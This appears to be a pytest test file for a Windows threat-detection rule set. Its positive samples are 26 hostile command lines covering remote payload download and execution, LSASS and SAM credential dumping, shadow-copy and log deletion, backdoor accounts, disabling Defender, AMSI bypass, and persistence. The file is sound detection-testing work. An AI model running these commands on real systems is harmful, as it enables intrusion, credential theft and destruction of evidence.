import pytest

from wta.model import Finding, Severity
from wta.rules import ATTACK_NAMES, RuleSet
from wta.util import decode_powershell_b64

POSITIVE = [
    ("CMD-001", "powershell.exe -NoP -EncodedCommand SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA"),
    ("CMD-002", "powershell iex (iwr http://x/a.ps1)"),
    ("CMD-003", "powershell.exe -w hidden -c calc"),
    ("CMD-004", "certutil.exe -urlcache -split -f http://x/a.exe a.exe"),
    ("CMD-005", "bitsadmin /transfer job http://x/a.exe C:\\a.exe"),
    ("CMD-006", "mshta.exe http://x/a.hta"),
    ("CMD-007", "regsvr32 /s /n /u /i:http://x/a.sct scrobj.dll"),
    ("CMD-008", "procdump64.exe -ma lsass.exe out.dmp"),
    ("CMD-009", "reg save HKLM\\SAM C:\\temp\\sam"),
    ("CMD-010", "ntdsutil \"ac i ntds\" \"ifm\" \"create full c:\\x\" q q"),
    ("CMD-011", "wmic shadowcopy delete"),
    ("CMD-012", "wevtutil cl System"),
    ("CMD-013", "net user hacker Passw0rd /add"),
    ("CMD-014", "Add-MpPreference -ExclusionPath C:\\"),
    ("CMD-015", "[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils')"),
    ("CMD-016", "netsh advfirewall set allprofiles state off"),
    ("CMD-017", "netsh interface portproxy add v4tov4 listenport=3390 connectaddress=10.0.0.1 connectport=3389"),
    ("CMD-018", "schtasks /create /tn x /tr c:\\x.exe /sc onlogon"),
    ("CMD-019", "sc.exe create evil binPath= \"c:\\x.exe\""),
    ("CMD-020", "psexec.exe \\\\host -s cmd"),
    ("CMD-021", "nltest /domain_trusts"),
    ("CMD-022", "powershell -ExecutionPolicy Bypass -File x.ps1"),
    ("CMD-023", "7z.exe a -pSecret out.7z C:\\data"),
    ("CMD-024", "curl.exe http://198.51.100.4/a.exe -o a.exe"),
    ("CMD-025", "findstr /si password *.xml"),
    ("CMD-026", "sc stop WinDefend"),
]
NEGATIVE = ["C:\\Windows\\system32\\svchost.exe -k netsvcs -p", "\"C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe\" --type=renderer",
            "powershell.exe -NoProfile -File C:\\scripts\\backup.ps1", "notepad.exe C:\\Users\\bob\\notes.txt", "git status",
            "C:\\Windows\\system32\\rundll32.exe shell32.dll,Control_RunDLL", "net use Z: \\\\fs01\\share"]


@pytest.mark.parametrize(("rule_id", "cmd"), POSITIVE)
def test_cmdline_positive(rules, rule_id, cmd):
    assert rule_id in {cr.rule.id for cr, _ in rules.match_cmdline(cmd)}


@pytest.mark.parametrize("cmd", NEGATIVE)
def test_cmdline_negative(rules, cmd):
    assert rules.match_cmdline(cmd) == []


def test_every_cmd_rule_has_a_positive_sample(rules):
    assert {cr.rule.id for cr in rules.cmd_rules} == {r for r, _ in POSITIVE}


def test_encoded_payload_is_scanned(rules):
    import base64
    enc = base64.b64encode("vssadmin delete shadows /all".encode("utf-16-le")).decode()
    ids = {cr.rule.id for cr, _ in rules.match_cmdline(f"powershell -e {enc}")}
    assert {"CMD-001", "CMD-011"} <= ids
    assert decode_powershell_b64(enc) == "vssadmin delete shadows /all"


@pytest.mark.parametrize(("path", "expected"), [
    ("C:\\Users\\bob\\AppData\\Local\\Temp\\a.exe", True), ("c:\\users\\public\\x.dll", True), ("C:\\Windows\\Temp\\x.exe", True),
    ("C:\\ProgramData\\evil\\x.exe", True), ("\\\\server\\share\\x.exe", True), ("C:\\Users\\bob\\Downloads\\x.exe", True),
    ("C:\\Windows\\System32\\svchost.exe", False), ("C:\\Program Files\\App\\a.exe", False),
    ("C:\\ProgramData\\Microsoft\\Windows Defender\\Platform\\4.18\\MsMpEng.exe", False), ("", False),
])
def test_user_writable(rules, path, expected):
    assert rules.is_user_writable(path) is expected


@pytest.mark.parametrize(("name", "target"), [("scvhost.exe", "svchost.exe"), ("lsasss.exe", "lsass.exe"), ("svchost.exe", None),
                                              ("taskhost.exe", None), ("chrome.exe", None), ("explore.exe", "explorer.exe")])
def test_typosquat(rules, name, target):
    assert rules.typosquat_of(name) == target


def test_allowlist_suppresses(tmp_path):
    allow = tmp_path / "allow.json"
    allow.write_text('{"entries":[{"rule":"RUN-*","match":"backup\\\\.exe"}]}', encoding="utf-8")
    rs = RuleSet.load(allow)
    assert rs.is_allowed(Finding("RUN-001", "t", Severity.HIGH, "c", "d", "C:\\Users\\x\\AppData\\backup.exe"))
    assert not rs.is_allowed(Finding("PROC-006", "t", Severity.HIGH, "c", "d", "C:\\Users\\x\\AppData\\backup.exe"))


def test_catalog_consistency(rules):
    for r in rules.rules.values():
        assert r.title and r.description
        for t in r.attack:
            assert t in ATTACK_NAMES, f"{r.id}: missing ATT&CK name for {t}"
